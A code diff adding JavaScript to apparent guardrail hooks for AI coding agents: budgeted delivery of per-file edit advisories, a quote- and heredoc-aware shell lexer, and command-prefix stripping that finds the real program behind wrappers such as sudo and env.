+     markWarned(prepared.sid, prepared.key, prepared.spelling);
+     gcOldState();
+     return true;
+   } catch {
+     warnedInProcess.add(inProcessKey(prepared.sid, prepared.key));
+     return false;
+   }
+ }
+
+ // The advisory for the first touch of `filePath` this session, or null. Prepares and
+ // acknowledges in one step, for callers that deliver the advice themselves.
+ function firstTouchAdvice(filePath, sessionId, isNewFile, cwd) {
+   const prepared = prepareAdvice(filePath, sessionId, isNewFile, cwd);
+   if (!prepared) return null;
+   const durable = acknowledgeAdvice(prepared);
+   const mode = durable || processPersists() ? prepared.mode : "advisory";
+   return { mode, context: prepared.context };
+ }
+
+ const ADVICE_NOTICE_RESERVE = 512;
+
+ // Selects prepared advice blocks inside `budget`: only whole blocks, in order, with
+ // `ADVICE_NOTICE_RESERVE` units kept for the omitted-target notice. Pure: acknowledges
+ // nothing. `fixedCost` is the size (in the budget's unit) of text the caller adds around
+ // the blocks, so the whole composed advice fits. Returns `{ selected, context }`
+ // (`context` includes the omitted-target notice).
+ function selectAdvice(blocks, budget, fixedCost = 0) {
+   const sep = "\n\n";
+   const pick = (room) => {
+     const selected = [];
+     const omitted = [];
+     let used = 0;
+     for (const b of blocks) {
+       const cost = adviceSize(b.context, budget.unit) + (selected.length > 0 ? sep.length : 0);
+       if (used + cost <= room) {
+         selected.push(b);
+         used += cost;
+       } else {
+         omitted.push(b);
+       }
+     }
+     return { selected, omitted };
+   };
+   const omittedNotice = (omitted) => {
+     const reminder = omitted.some((b) => b.agentRead)
+       ? " Agent-read files: see `.bkit/authoring.md` § Which Sections Apply."
+       : "";
+     return `[bkit GateGuard] ${omitted.length} target${omitted.length === 1 ? "" : "s"} omitted (output limit); they stay unacknowledged and are advised on a later edit.${reminder}`;
+   };
+   let { selected, omitted } = pick(
+     budget.limit - (fixedCost > 0 ? 0 : ADVICE_NOTICE_RESERVE) - fixedCost,
+   );
+   if (fixedCost > 0 && omitted.length > 0) {
+     // Composed advice counts its own text, so the omitted-target notice is sized exactly
+     // (worst case: every block omitted) instead of by the fixed reserve.
+     const noticeRoom = adviceSize(omittedNotice(blocks), budget.unit) + sep.length;
+     ({ selected, omitted } = pick(budget.limit - fixedCost - noticeRoom));
+   }
+   const texts = selected.map((b) => b.context);
+   if (omitted.length > 0) texts.push(omittedNotice(omitted));
+   return { selected, context: texts.join(sep) };
+ }
+
+ // Records the selected blocks once their route has delivered them. Returns the mode to
+ // report: a deny only when every record is durable (or the process outlives the call).
+ function acknowledgeSelected(selected) {
+   if (selected.length === 0) return "advisory";
+   let durable = true;
+   for (const b of selected) if (!acknowledgeAdvice(b)) durable = false;
+   return durable || processPersists() ? selected[0].mode : "advisory";
+ }
+
+ // Delivers prepared advice blocks inside `budget` (see `selectAdvice`). Acknowledges exactly
+ // the selected blocks, and only when `verified` says the route reaches the model. Returns
+ // `{ mode, context }` or null when there is nothing to say.
+ function deliverAdvice(blocks, budget, verified, fixedCost = 0) {
+   if (blocks.length === 0) return null;
+   const { selected, context } = selectAdvice(blocks, budget, fixedCost);
+   return { mode: verified ? acknowledgeSelected(selected) : "advisory", context };
+ }
+
+ // Prepared per-file blocks for the exact targets of a shell edit. Shell targets are
+ // relative to the evidence root (`ctx.root`, else `ctx.cwd`); they normalize to the same
+ // absolute identity the edit tools record, so both channels share one warning. A shell
+ // edit is advisory only and never a new-file reuse check: the file may not exist yet.
+ function shellTargetBlocks(targets, ctx, sessionId, agentId) {
+   const base = (ctx && (ctx.root || ctx.cwd)) || process.cwd();
+   const sid = dedupKey(sessionId, agentId);
+   const blocks = [];
+   const seen = new Set();
+   for (const t of targets || []) {
+     const prepared = prepareAdvice(t, sid, false, base);
+     if (!prepared || seen.has(prepared.key)) continue;
+     seen.add(prepared.key);
+     // The record carries only the normalized path: the relative spelling is shell-local.
+     prepared.spelling = prepared.key;
+     blocks.push(prepared);
+   }
+   return blocks;
+ }
+
+ // --- Shared shell lexer: spliced into every guardrails and ReadGuard hook.
+ // Plain quote-aware tokenization with no host imports or runtime dependencies.
+
+ const SHELL_LEX_MAX_DEPTH = 3;
+
+ /** Matching `)` of a `$(` whose body starts at `from`; quotes and nesting aware. */
+ function matchParen(text, from) {
+   let depth = 1;
+   let quote = "";
+   const heredocs = [];
+   for (let i = from; i < text.length; i++) {
+     const ch = text[i];
+     if (quote) {
+       if (ch === "\\" && (quote === '"' || quote === "$'")) i++;
+       else if (ch === quote[quote.length - 1]) quote = "";
+       continue;
+     }
+     if (ch === "<" && text[i + 1] === "<" && text[i + 2] !== "<" && text[i + 2] !== "(") {
+       const m = /^<<(-?)[ \t]*(?:'([^'\n]*)'|"([^"\n]*)"|\\?([A-Za-z0-9_.-]+))/.exec(
+         text.slice(i, i + 200),
+       );
+       if (m) {
+         heredocs.push({ delim: m[2] ?? m[3] ?? m[4], strip: m[1] === "-" });
+         i += m[0].length - 1;
+         continue;
+       }
+     }
+     if (ch === "\n" && heredocs.length > 0) {
+       // Heredoc bodies are data: skip to the line holding each delimiter.
+       let pos = i + 1;
+       for (const h of heredocs) {
+         while (pos < text.length) {
+           let eol = text.indexOf("\n", pos);
+           if (eol < 0) eol = text.length;
+           let line = text.slice(pos, eol);
+           if (h.strip) line = line.replace(/^\t+/, "");
+           pos = eol + 1;
+           if (line === h.delim) break;
+         }
+       }
+       heredocs.length = 0;
+       i = pos - 2;
+       continue;
+     }
+     if (ch === "\\") i++;
+     else if (ch === "$" && text[i + 1] === "$") i++;
+     else if (ch === "$" && text[i + 1] === "'") {
+       quote = "$'";
+       i++;
+     } else if (ch === "$" && text[i + 1] === '"') {
+       quote = '"';
+       i++;
+     } else if (ch === "'" || ch === '"') quote = ch;
+     else if (ch === "(") depth++;
+     else if (ch === ")" && --depth === 0) return i;
+   }
+   return text.length;
+ }
+
+ const ANSI_C_SIMPLE = {
+   a: "\x07",
+   b: "\b",
+   e: "\x1b",
+   E: "\x1b",
+   f: "\f",
+   n: "\n",
+   r: "\r",
+   t: "\t",
+   v: "\v",
+   "\\": "\\",
+   "'": "'",
+   '"': '"',
+   "?": "?",
+ };
+
+ /** Decode one ANSI-C escape starting at `text[j]` (`text[j - 1] === "\\"`). */
+ function decodeAnsiCEscape(text, j) {
+   const esc = text[j];
+   if (Object.hasOwn(ANSI_C_SIMPLE, esc)) return { ch: ANSI_C_SIMPLE[esc], end: j, nul: false };
+   if ((esc === "x" || esc === "u" || esc === "U") && /^[0-9A-Fa-f]/.test(text[j + 1] || "")) {
+     const max = esc === "x" ? 2 : esc === "u" ? 4 : 8;
+     const hex = text.slice(j + 1, j + 1 + max).match(/^[0-9A-Fa-f]+/)[0];
+     const code = parseInt(hex, 16);
+     const ch =
+       code === 0
+         ? ""
+         : esc === "x"
+           ? String.fromCharCode(code)
+           : code <= 0x10ffff
+             ? String.fromCodePoint(code)
+             : "\ufffd";
+     return { ch, end: j + hex.length, nul: code === 0 };
+   }
+   if (/[0-7]/.test(esc)) {
+     const oct = text.slice(j, j + 3).match(/^[0-7]+/)[0];
+     const code = parseInt(oct, 8) & 0xff;
+     return {
+       ch: code === 0 ? "" : String.fromCharCode(code),
+       end: j + oct.length - 1,
+       nul: code === 0,
+     };
+   }
+   if (esc === "c" && j + 1 < text.length) {
+     const code = text[j + 1].charCodeAt(0) & 0x1f;
+     return { ch: code === 0 ? "" : String.fromCharCode(code), end: j + 1, nul: code === 0 };
+   }
+   return { ch: "\\" + esc, end: j, nul: false };
+ }
+
+ /** Parse `$'...'` with opening `'` at `quotePos`: `{ value, end, unterminated }`. */
+ function decodeAnsiCQuote(text, quotePos) {
+   let value = "";
+   let nul = false;
+   for (let j = quotePos + 1; j < text.length; j++) {
+     if (text[j] === "'") return { value, end: j, unterminated: false };
+     if (text[j] !== "\\") {
+       if (!nul) value += text[j];
+       continue;
+     }
+     if (j + 1 >= text.length) break;
+     const d = decodeAnsiCEscape(text, j + 1);
+     if (d.nul) nul = true;
+     else if (!nul) value += d.ch;
+     j = d.end;
+   }
+   return { value, end: text.length, unterminated: true };
+ }
+
+ /** Matching `` ` `` of a backtick substitution starting at `from`, or -1 when unclosed. */
+ function findBacktickEnd(text, from) {
+   for (let j = from + 1; j < text.length; j++) {
+     if (text[j] === "\\" && j + 1 < text.length && /[\\$`]/.test(text[j + 1])) j++;
+     else if (text[j] === "`") return j;
+   }
+   return -1;
+ }
+
+ /**
+  * Parse `text` into command items: `{ kind: "cmd", words, dyn, redirects, heredoc,
+  * stdinFile, hereString, piped, procSubs, redirected, unterminated, term }` plus `open` /
+  * `close` scope markers around subshells and substitutions. Quotes, escapes, comments,
+  * heredoc bodies and substitutions are honoured. `redirected` is true when the command
+  * carries any `<` / `>` operator (fd duplications, closes and dangling operators included),
+  * `unterminated` when a quote in it never closes, and `term` is the operator that ended it
+  * (`;`, `&`, `&&`, `|`, `||`, `|&`; empty at a newline or the end of the text). `st` and
+  * `depth` default when omitted (ReadGuard plain-read checks).
+  */
+ function lexShell(text, st = null, depth = 0) {
+   const maxDepth =
+     typeof EVIDENCE_LIMITS === "object" && EVIDENCE_LIMITS
+       ? EVIDENCE_LIMITS.depth
+       : SHELL_LEX_MAX_DEPTH;
+   const items = [];
+   let cmd = newLexCommand();
+   let cur = newLexWord();
+   let pending = null;
+   let pipedFromPrev = false;
+   const heredocs = [];
+
+   function newLexCommand() {
+     return {
+       kind: "cmd",
+       words: [],
+       dyn: new Set(),
+       redirects: [],
+       heredoc: null,
+       stdinFile: null,
+       hereString: null,
+       piped: false,
+       procSubs: [],
+       redirected: false,
+       unterminated: false,
+       term: "",
+     };
+   }
+   function newLexWord() {
+     return { t: "", started: false, dyn: false, quoted: false, digits: true };
+   }
+   function pushWord() {
+     if (!cur.started) return;
+     const word = cur;
+     cur = newLexWord();
+     if (word.dyn) cmd.dyn.add(word.t);
+     if (pending) {
+       const r = pending;
+       pending = null;
+       if (r.op === "<<") heredocs.push({ cmd, delim: word.t, quoted: word.quoted, strip: r.strip });
+       else if (r.op === "<") cmd.stdinFile = word.t;
+       else if (r.op === "<<<") cmd.hereString = word.t;
+       else if (r.op === ">" && !r.ignore) cmd.redirects.push(word.t);
+       else if (r.op === ">" && r.dup && !/^(\d+|-)$/.test(word.t)) cmd.redirects.push(word.t);
+       return;
+     }
+     cmd.words.push(word.t);
+   }
+   function endCommand(pipe, term = "") {
+     pushWord();
+     pending = null;
+     if (cmd.words.length > 0 || cmd.redirects.length > 0 || cmd.stdinFile || cmd.heredoc) {
+       cmd.piped = pipedFromPrev;
+       cmd.term = term;
+       items.push(cmd);
+     }
+     pipedFromPrev = pipe;
+     cmd = newLexCommand();
+   }
+   function subshell(body) {
+     if (depth + 1 > maxDepth) {
+       // Too deep a nesting skips that body only: the commands after it are still judged.
+       if (st && typeof evidenceLimit === "function") evidenceLimit(st, "depth", false);
+       return;
+     }
+     items.push({ kind: "open" });
+     items.push(...lexShell(body, st, depth + 1));
+     items.push({ kind: "close" });
+   }
+   function add(ch) {
+     cur.t += ch;
+     cur.started = true;
+     if (!/\d/.test(ch)) cur.digits = false;
+   }
+   function scanParamExpansion(openBrace, outerDouble) {
+     const stack = [outerDouble ? "{d" : "{"];
+     for (let j = openBrace + 1; j < text.length; j++) {
+       if (st && j % 512 === 0 && typeof evidenceExpired === "function" && evidenceExpired(st)) {
+         return text.length;
+       }
+       const top = stack[stack.length - 1];
+       const c = text[j];
+       if (c === "\\") {
+         if (j + 1 >= text.length) break;
+         j++;
+         continue;
+       }
+       if (top === '"') {
+         if (c === '"') stack.pop();
+         else if (c === "$" && text[j + 1] === "(") {
+           const end = matchParen(text, j + 2);
+           if (text[j + 2] !== "(") subshell(text.slice(j + 2, end));
+           if (end >= text.length) break;
+           j = end;
+         } else if (c === "$" && text[j + 1] === "{") {
+           stack.push("{d");
+           j++;
+         } else if (c === "`") {
+           const end = findBacktickEnd(text, j);
+           subshell(text.slice(j + 1, end < 0 ? text.length : end));
+           if (end < 0) break;
+           j = end;
+         }
+         continue;
+       }
+       if (c === "}") {
+         stack.pop();
+         if (stack.length === 0) return j;
+         continue;
+       }
+       if (c === "'" && top === "{") {
+         const end = text.indexOf("'", j + 1);
+         if (end < 0) break;
+         j = end;
+       } else if (c === "$" && text[j + 1] === "'" && top === "{") {
+         const q = decodeAnsiCQuote(text, j + 1);
+         if (q.unterminated) break;
+         j = q.end;
+       } else if (c === "$" && text[j + 1] === '"' && top === "{") {
+         stack.push('"');
+         j++;
+       } else if (c === '"') {
+         stack.push('"');
+       } else if (c === "$" && text[j + 1] === "(") {
+         const end = matchParen(text, j + 2);
+         if (text[j + 2] !== "(") subshell(text.slice(j + 2, end));
+         if (end >= text.length) break;
+         j = end;
+       } else if (c === "$" && text[j + 1] === "{") {
+         stack.push(top);
+         j++;
+       } else if (c === "`") {
+         const end = findBacktickEnd(text, j);
+         subshell(text.slice(j + 1, end < 0 ? text.length : end));
+         if (end < 0) break;
+         j = end;
+       }
+     }
+     cmd.unterminated = true;
+     return text.length;
+   }
+   function expansion(i, inDouble = false) {
+     // text[i] === "$"; returns the index of the last consumed char.
+     const next = text[i + 1];
+     if (next === "(") {
+       const end = matchParen(text, i + 2);
+       if (end >= text.length) cmd.unterminated = true;
+       if (text[i + 2] !== "(") subshell(text.slice(i + 2, end));
+       cur.dyn = true;
+       cur.t += "\u0000";
+       cur.started = true;
+       cur.digits = false;
+       return end;
+     }
+     if (next === "{") {
+       const end = scanParamExpansion(i + 1, inDouble);
+       cur.dyn = true;
+       cur.t += text.slice(i, end + 1);
+       cur.started = true;
+       cur.digits = false;
+       return end;
+     }
+     if (next === "$") {
+       // `$$` is the process id: consume both so the second `$` cannot open `$'...'`.
+       cur.dyn = true;
+       add("$");
+       add("$");
+       return i + 1;
+     }
+     if (next && /[A-Za-z0-9_@*#?!-]/.test(next)) cur.dyn = true;
+     add("$");
+     return i;
+   }
+   function backtick(i) {
+     const end = findBacktickEnd(text, i);
+     if (end < 0) cmd.unterminated = true;
+     subshell(text.slice(i + 1, end < 0 ? text.length : end));
+     cur.dyn = true;
+     cur.t += "\u0000";
+     cur.started = true;
+     cur.digits = false;
+     return end < 0 ? text.length : end;
+   }
+   function readDoubleQuote(quotePos) {
+     cur.started = true;
+     cur.quoted = true;
+     cur.digits = false;
+     let j = quotePos + 1;
+     for (; j < text.length && text[j] !== '"'; j++) {
+       const c = text[j];
+       if (c === "\\" && j + 1 < text.length) {
+         const n = text[j + 1];
+         if (n === "\n") j++;
+         else if (/["\\$`]/.test(n)) cur.t += text[++j];
+         else cur.t += c;
+       } else if (c === "$") j = expansion(j, true);
+       else if (c === "`") j = backtick(j);
+       else cur.t += c;
+     }
+     if (j >= text.length) cmd.unterminated = true;
+     return j;
+   }
+   function readHeredocBodies(from) {
+     let i = from;
+     for (const h of heredocs.splice(0)) {
+       const lines = [];
+       while (i < text.length) {
+         let eol = text.indexOf("\n", i);
+         if (eol < 0) eol = text.length;
+         const line = text.slice(i, eol);
+         i = Math.min(eol + 1, text.length);
+         if ((h.strip ? line.replace(/^\t+/, "") : line) === h.delim) break;
+         lines.push(line);
+       }
+       h.cmd.heredoc = { body: lines.join("\n"), quoted: h.quoted };
+     }
+     return i;
+   }
+
+   // Inside `(( ))` and `$[ ]`, `<<` is a shift, not a heredoc; the lexer cannot tell the
+   // two apart in every shape, so it reads a shift as plain text and raises a limit.
+   let arithParens = 0;
+   let arithBrackets = 0;
+
+   for (let i = 0; i < text.length; i++) {
+     if (st && i % 512 === 0 && typeof evidenceExpired === "function" && evidenceExpired(st)) break;
+     const ch = text[i];
+     if (ch === "\\") {
+       if (text[i + 1] === "\n") {
+         i++;
+         continue;
+       }
+       if (i + 1 < text.length) add(text[++i]);
+       cur.quoted = true;
+       continue;
+     }
+     if (ch === "'") {
+       const end = text.indexOf("'", i + 1);
+       if (end < 0) cmd.unterminated = true;
+       cur.t += text.slice(i + 1, end < 0 ? text.length : end);
+       cur.started = true;
+       cur.quoted = true;
+       cur.digits = false;
+       i = end < 0 ? text.length : end;
+       continue;
+     }
+     if (ch === '"') {
+       i = readDoubleQuote(i);
+       continue;
+     }
+     if (ch === "`") {
+       i = backtick(i);
+       continue;
+     }
+     if (ch === "$") {
+       if (text[i + 1] === "'") {
+         const q = decodeAnsiCQuote(text, i + 1);
+         cur.t += q.value;
+         cur.started = true;
+         cur.quoted = true;
+         cur.digits = false;
+         if (q.unterminated) cmd.unterminated = true;
+         i = q.end;
+       } else if (text[i + 1] === '"') {
+         i = readDoubleQuote(i + 1);
+       } else {
+         i = expansion(i, false);
+       }
+       continue;
+     }
+     if (ch === "#" && !cur.started) {
+       const eol = text.indexOf("\n", i);
+       i = eol < 0 ? text.length : eol - 1;
+       continue;
+     }
+     if (ch === "\n") {
+       endCommand(false);
+       i = readHeredocBodies(i + 1) - 1;
+       continue;
+     }
+     if (/\s/.test(ch)) {
+       pushWord();
+       continue;
+     }
+     if (ch === ";") {
+       endCommand(false, ";");
+       continue;
+     }
+     if (ch === "&") {
+       if (text[i + 1] === "&") {
+         endCommand(false, "&&");
+         i++;
+       } else if (text[i + 1] === ">") {
+         pushWord();
+         cmd.redirected = true;
+         pending = { op: ">", ignore: false };
+         i += text[i + 2] === ">" ? 2 : 1;
+       } else {
+         endCommand(false, "&");
+       }
+       continue;
+     }
+     if (ch === "|") {
+       const term = text[i + 1] === "|" ? "||" : text[i + 1] === "&" ? "|&" : "|";
+       endCommand(true, term);
+       if (term === "||") {
+         pipedFromPrev = false;
+         i++;
+       } else if (term === "|&") i++;
+       continue;
+     }
+     if (ch === "(" || ch === ")") {
+       if (ch === ")") arithParens = Math.max(0, arithParens - 1);
+       else if (arithParens > 0 || (text[i + 1] === "(" && !cur.started)) arithParens++;
+       endCommand(false);
+       items.push({ kind: ch === "(" ? "open" : "close" });
+       continue;
+     }
+     if ((ch === "<" || ch === ">") && text[i + 1] === "(") {
+       // Process substitution: its body runs, and the word is a path to its output.
+       const end = matchParen(text, i + 2);
+       subshell(text.slice(i + 2, end));
+       cmd.procSubs.push(text.slice(i + 2, end));
+       cur.dyn = true;
+       cur.t += "\u0000";
+       cur.started = true;
+       cur.digits = false;
+       i = end;
+       continue;
+     }
+     if (ch === "<" && text[i + 1] === "<" && (arithParens > 0 || arithBrackets > 0)) {
+       if (st && typeof evidenceLimit === "function") evidenceLimit(st, "arith-heredoc", false);
+       add("<");
+       add("<");
+       i++;
+       continue;
+     }
+     if (ch === ">" || ch === "<") {
+       cmd.redirected = true;
+       let fd = false;
+       let stdoutFd = false;
+       if (cur.started && cur.digits && !cur.quoted) {
+         fd = true;
+         stdoutFd = ch === ">" && cur.t === "1";
+         cur = newLexWord();
+       } else pushWord();
+       let op = ch;
+       let strip = false;
+       let ignore = fd && !stdoutFd;
+       let dup = false;
+       let j = i + 1;
+       if (ch === ">") {
+         if (text[j] === ">" || text[j] === "|") j++;
+         else if (text[j] === "&") {
+           ignore = true;
+           dup = !fd || stdoutFd;
+           j++;
+         }
+       } else if (text[j] === "<") {
+         j++;
+         if (text[j] === "<") {
+           op = "<<<";
+           j++;
+         } else {
+           op = "<<";
+           if (text[j] === "-") {
+             strip = true;
+             j++;
+           }
+         }
+       } else if (text[j] === "&") {
+         op = ">";
+         ignore = true;
+         j++;
+       } else if (text[j] === ">") {
+         j++;
+       }
+       i = j - 1;
+       pending = { op, strip, ignore, dup };
+       continue;
+     }
+     if (!cur.started && ch === "~") cur.dyn = true;
+     if (ch === "*" || ch === "?" || ch === "[") cur.dyn = true;
+     if (ch === "[" && (arithBrackets > 0 || cur.t.endsWith("$"))) arithBrackets++;
+     else if (ch === "]" && arithBrackets > 0) arithBrackets--;
+     add(ch);
+   }
+   endCommand(false);
+   readHeredocBodies(text.length);
+   return items;
+ }
+
+ // --- Shell command unwrapping: shared across all five guardrails hooks.
+ // Needs `path` in scope and `matchParen` / `lexShell` from `shell-lex.js`.
+
+ /** Wrappers that precede the real command; skipped when finding a command's program. */
+ const CMD_WRAPPERS = new Set([
+   "sudo",
+   "env",
+   "time",
+   "nohup",
+   "nice",
+   "command",
+   "exec",
+   "xargs",
+   "timeout",
+   "stdbuf",
+   "builtin",
+   "noglob",
+   "doas",
+   "setsid",
+   "busybox",
+ ]);
+
+ /** Per program (wrappers too): the short letters and long options whose value is the next word. */
+ const VALUE_OPTIONS = {
+   grep: [
+     "ABCDdefm",
+     [
+       "--regexp",
+       "--file",
+       "--after-context",
+       "--before-context",
+       "--context",
+       "--max-count",
+       "--include",
+       "--exclude",
+       "--exclude-dir",
+       "--label",
+     ],
+   ],
+   rg: [
+     "ABCMTefgjmrt",
+     [
+       "--regexp",
+       "--file",
+       "--glob",
+       "--iglob",
+       "--type",
+       "--type-not",
+       "--max-count",
+       "--after-context",
+       "--before-context",
+       "--context",
+       "--replace",
+       "--max-depth",
+       "--threads",
+     ],
+   ],
+   ag: ["ABCGgm", ["--after", "--before", "--context", "--max-count", "--file-search-regex"]],
+   sed: ["efl", ["--expression", "--file", "--line-length"]],
+   awk: ["Ffv", ["--file", "--assign", "--field-separator"]],
+   sort: ["kotST", ["--key", "--output", "--field-separator"]],
+   cut: ["bcdf", ["--bytes", "--characters", "--delimiter", "--fields"]],
+   head: ["cn", ["--bytes", "--lines"]],
+   tail: ["cn", ["--bytes", "--lines"]],
+   scp: ["cFiJloPS", []],
+   rsync: ["e", ["--rsh"]],
+   xargs: ["InPLsdEaJ", ["--max-args", "--max-procs", "--max-chars", "--delimiter", "--arg-file"]],
+   sudo: [
+     "ughpCDRTUrt",
+     [
+       "--user",
+       "--group",
+       "--host",
+       "--prompt",
+       "--chdir",
+       "--chroot",
+       "--close-from",
+       "--other-user",
+       "--role",
+       "--type",
+     ],
+   ],
+   doas: ["uC", []],
+   nice: ["n", ["--adjustment"]],
+   env: ["uCSa", ["--unset", "--chdir", "--split-string", "--argv0"]],
+   timeout: ["ks", ["--kill-after", "--signal"]],
+   exec: ["a", []],
+   stdbuf: ["ioe", ["--input", "--output", "--error"]],
+   pnpm: ["CF", ["--dir", "--filter", "--workspace-concurrency"]],
+   npm: ["C", ["--prefix", "--workspace", "--userconfig"]],
+   bun: ["", ["--cwd", "--config"]],
+ };
+ VALUE_OPTIONS.egrep = VALUE_OPTIONS.fgrep = VALUE_OPTIONS.grep;
+
+ /** Whether option word `w` takes the next word as its value by `spec`, a `VALUE_OPTIONS` row. */
+ function takesValue(spec, w) {
+   if (!spec || w.length < 2 || w.includes("=")) return false;
+   if (w.startsWith("--")) return spec[1].includes(w);
+   // The first value letter of a cluster takes the rest of the word (`-uroot`), so the next
+   // word is its value only when that letter ends the cluster (`-Eu root`).
+   return [...w.slice(1)].findIndex((ch) => spec[0].includes(ch)) === w.length - 2;
+ }
+
+ const SHELLS = new Set(["sh", "bash", "zsh", "dash", "ksh"]);
+
+ /** A word that is safe to pass to a shell unquoted. */
+ const PLAIN_WORD_RE = /^[A-Za-z0-9_\/.,:=+@%-]+$/;
+
+ /**
+  * A host's command field as shell text: a string as is; an argv array with each element
+  * shell-quoted, so `["bash", "-lc", "git push -f"]` reads its script as one word. Else null.
+  */
+ function shellCommandText(command) {
+   if (typeof command === "string") return command;
+   if (!Array.isArray(command) || !command.every((w) => typeof w === "string")) return null;
+   return command
+     .map((w) => (PLAIN_WORD_RE.test(w) ? w : "'" + w.split("'").join("'\\''") + "'"))
+     .join(" ");
+ }
+
+ /**
+  * A shell's script source: `{ script }` for the operand of `-c`, `{ stdin: true }` when it reads
+  * stdin (no operand, `-s`, `-`), or `{ operand }` for a script file. Options are read the way
+  * bash reads them: every option word before the first operand, `-o` / `-O` take a value, and
+  * `--` or `-` ends the options.
+  */
+ function shellScriptSource(words) {
+   let dashC = false;
+   let dashS = false;
+   let i = 1;
+   for (; i < words.length; i++) {
+     const w = words[i];
+     if (w === "--" || w === "-") {
+       i++;
+       break;
+     }
+     if (!/^[-+]/.test(w)) break;
+     if (w.startsWith("--")) {
+       if (w === "--rcfile" || w === "--init-file") i++;
+       continue;
+     }
+     if (w[0] === "-" && w.includes("c")) dashC = true;
+     if (w[0] === "-" && w.includes("s")) dashS = true;
+     if (/[oO]/.test(w)) i++;
+   }
+   if (dashC) return { script: words[i] };
+   if (dashS || i >= words.length) return { stdin: true };
+   return { operand: words[i] };
+ }
+
+ /** The text a command prints when it only prints literal text (`echo`, `printf`, `cat <<`), else null. */
+ function literalOutput(item, words) {
+   const program = (words[0] || "").replace(/^.*\//, "");
+   if (program === "cat" && words.length === 1) {
+     if (item.heredoc) return item.heredoc.body;
+     if (item.hereString !== null) return item.hereString;
+     return null;
+   }
+   const args = words.slice(1).map((w) => w.replace(/\u0000/g, ""));
+   if (program === "echo") {
+     while (/^-[neE]+$/.test(args[0] || "")) args.shift();
+     return args.join(" ");
+   }
+   if (program === "printf" && args.length > 0) {
+     return args.length > 1 ? args.slice(1).join("\n") : args[0].replace(/\\n/g, "\n");
+   }
+   return null;
+ }
+
+ /** `text` cut to at most `limit` bytes of UTF-8, at the last whole character. */
+ function cutUtf8(text, limit) {
+   const buf = Buffer.from(text, "utf8");
+   if (buf.length <= limit) return text;
+   let end = limit;
+   // A continuation byte (10xxxxxx) at the cut belongs to a character that does not fit.
+   while (end > 0 && (buf[end] & 0xc0) === 0x80) end--;
+   return buf.subarray(0, end).toString("utf8");
+ }
+
+ /** Each `$(…)` and backtick body in an unquoted heredoc body, which the shell expands. */
+ function heredocSubstitutions(body) {
+   const out = [];
+   for (let i = 0; i < body.length; i++) {
+     if (body[i] === "\\") i++;
+     else if (body[i] === "$" && body[i + 1] === "(" && body[i + 2] !== "(") {
+       const end = matchParen(body, i + 2);
+       out.push(body.slice(i + 2, end));
+       i = end;
+     } else if (body[i] === "`") {
+       const end = body.indexOf("`", i + 1);
+       out.push(body.slice(i + 1, end < 0 ? body.length : end));
+       i = end < 0 ? body.length : end;
+     }
+   }
+   return out;
+ }
+
+ const EVIDENCE_LIMITS = {
+   commandBytes: 256 * 1024,
+   depth: 3,
+   targets: 64,
+   targetChars: 160,
+   deadlineMs: 200,
+ };
+
+ /**
+  * The call context a hook passes: the effective directory, the workspace root, and `dirs`,
+  * the directories that locate the network allowlist, most authoritative first: the workspace
+  * roots (Cursor `workspace_roots`; Antigravity `workspacePaths`, carried over by its payload
+  * adapter), the payload `cwd` (Claude, Codex, Cursor), then the hook process's own cwd —
+  * which on Antigravity is the plugin dir, not the repo.
+  */
+ function hookContext(payload) {
+   const p = payload && typeof payload === "object" ? payload : {};
+   const roots = Array.isArray(p.workspace_roots) ? p.workspace_roots : [];
+   const root = roots.find((r) => typeof r === "string" && r) || undefined;
+   const cwd = typeof p.cwd === "string" && p.cwd ? p.cwd : undefined;
+   const dirs = [...roots, cwd, process.cwd()].filter((d) => typeof d === "string" && d !== "");
+   return { cwd, root, dirs };
+ }
+
+ /** This process's own CPU time in ms; scheduler contention does not inflate it. */
+ function cpuMs() {
+   const u = process.cpuUsage();
+   return (u.user + u.system) / 1000;
+ }
+
+ function newEvidence(ctx) {
+   const cwd = path.resolve((ctx && ctx.cwd) || process.cwd());
+   const root = path.resolve((ctx && ctx.root) || (ctx && ctx.cwd) || process.cwd());
+   return {
+     root,
+     baseCwd: cwd,
+     targets: [],
+     seen: new Set(),
+     uncertain: new Set(),
+     limit: null,
+     halted: false,
+     startWall: Date.now(),
+     startCpu: cpuMs(),
+   };
+ }
+
+ /** Record the first limit; `halt` stops all further analysis (a prefix is kept). */
+ function evidenceLimit(st, reason, halt = true) {
+   if (!st.limit) st.limit = reason;
+   if (halt) st.halted = true;
+ }
+
+ function evidenceExpired(st) {
+   if (st.halted) return true;
+   // The deadline counts the process's own CPU time, so machine load cannot trip it;
+   // a wall-clock backstop (4x) still bounds a stalled process.
+   if (
+     cpuMs() - st.startCpu > EVIDENCE_LIMITS.deadlineMs ||
+     Date.now() - st.startWall > EVIDENCE_LIMITS.deadlineMs * 4
+   ) {
+     evidenceLimit(st, "deadline");
+     return true;
+   }
+   return false;
+ }
+
+ const KEYWORD_PREFIX = new Set([
+   "then",
+   "do",
+   "else",
+   "elif",
+   "if",
+   "while",
+   "until",
+   "!",
+   "{",
+   "}",
+   "time",
+ ]);
+
+ /**
+  * Strip assignments, wrappers (with their options, the arguments those options take and
+  * the `timeout` duration), reserved words and a `function NAME` head ahead of the real program.
+  * `prefix` is the stripped words.
+  */
+ function stripCommandPrefix(words) {
+   let i = 0;
+   while (i < words.length) {
+     const word = words[i];
+     const isAssign = /^[A-Za-z_][A-Za-z0-9_]*=/.test(word);
+     const wrapper = isAssign ? "" : word.replace(/^.*\//, "");
+     if (
+       !isAssign &&
+       !CMD_WRAPPERS.has(wrapper) &&
+       !KEYWORD_PREFIX.has(word) &&
+       word !== "function"
+     ) {
+       break;
+     }
+     // `function NAME` heads a definition; its body is the command.
+     i += word === "function" ? 2 : 1;
+     if (!CMD_WRAPPERS.has(wrapper)) continue;
+     while (
+       i < words.length &&
+       ((words[i].startsWith("-") && words[i].length > 1) || (wrapper === "env" && words[i] === "-"))
+     ) {
+       const opt = words[i++];
+       if (opt === "--") break;
+       if (takesValue(VALUE_OPTIONS[wrapper], opt)) i++;
+     }
+     if (wrapper === "timeout" && i < words.length) i++;
+   }
+   return { words: words.slice(i), prefix: words.slice(0, i) };
+ }
+
+ /** Extract the inline or next-word script of an `env` `-S` / `--split-string` option. */
+ function envSplitValue(opt, next) {
+   if (opt === "--split-string") return next || "";
+   if (opt.startsWith("--split-string=")) return opt.slice("--split-string=".length);
+   if (opt.startsWith("--") || opt === "-") return null;
+   const idx = [...opt.slice(1)].findIndex((ch) => VALUE_OPTIONS.env[0].includes(ch));
+   if (idx < 0 || opt[idx + 1] !== "S") return null;
+   return opt.slice(idx + 2) || next || "";
+ }
+
